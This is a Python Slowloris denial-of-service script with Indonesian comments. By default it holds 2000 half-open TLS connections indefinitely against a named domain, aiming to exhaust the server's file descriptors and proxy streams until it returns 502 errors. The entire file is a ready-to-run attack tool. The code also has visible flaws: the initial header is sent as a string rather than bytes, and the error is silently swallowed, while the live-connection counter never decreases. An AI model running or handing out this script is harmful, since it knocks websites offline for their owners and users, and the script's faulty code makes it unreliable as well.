#!/usr/bin/env python3
"""Slowloris: tahan N koneksi TLS open dengan header belum lengkap + drip body.
Bertujuan Exhaust file descriptor (ulimit laptop sering 1024) dan stream cloudflared,
supaya Caddy/backend gak bisa terima koneksi baru -> 502/52x.
usage: python3 slow.py [url] [-c conns] [-z seconds]  (default 2000 conns, tak terbatas)
"""
import ssl, socket, sys, time, random, threading

url = 'https://hallojanu.me/'
conns = 2000
dur = 0  # 0 = forever

args = sys.argv[1:]
i = 0
while i < len(args):
    a = args[i]
    if a == '-c':
        conns = int(args[i + 1]); i += 2
    elif a == '-z':
        dur = int(args[i + 1]); i += 2
    elif not a.startswith('-'):
        url = a; i += 1
    else:
        i += 1

from urllib.parse import urlparse
p = urlparse(url)
host = p.hostname
port = p.port or 443
path = p.path or '/'

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

stop_at = time.time() + dur if dur else float('inf')
alive = 0
lock = threading.Lock()

def worker(idx):
    global alive
    n = 0
    while time.time() < stop_at:
        try:
            raw = socket.create_connection((host, port), timeout=10)
            s = ctx.wrap_socket(raw, server_hostname=host)
            s.settimeout(30)
            # header POST belum lengkap -> server nunggu, koneksi ditahan
            s.sendall(
                f'POST {path} HTTP/1.1\r\n'
                f'Host: {host}\r\n'
                f'User-Agent: Mozilla/5.0 (X11; Linux x86_64)\r\n'
                f'Content-Type: application/x-www-form-urlencoded\r\n'
                f'Content-Length: 99999999\r\n'
            )
            with lock:
                alive += 1
            # drip: kirim header acak + body dikit tiap beberapa detik, gak pernah selesai
            n = 0
            while time.time() < stop_at:
                time.sleep(random.uniform(3, 8))
                s.sendall(f'X-Pad-{n}: {"a" * random.randint(40, 200)}\r\n'.encode())
                s.sendall(b'x' * random.randint(16, 256))
                n += 1
        except Exception:
            pass
        # koneksi diputus server -> reconnect langsung, maintain jumlah conns

threads = []
for i in range(conns):
    t = threading.Thread(target=worker, args=(i,), daemon=True)
    t.start()
    threads.append(t)
    if (i + 1) % 200 == 0:
        print(f'spawned {i + 1} conns, alive={alive}', flush=True)

while time.time() < stop_at:
    time.sleep(5)
    with lock:
        print(f'[{time.strftime("%H:%M:%S")}] alive={alive}/{conns}', flush=True)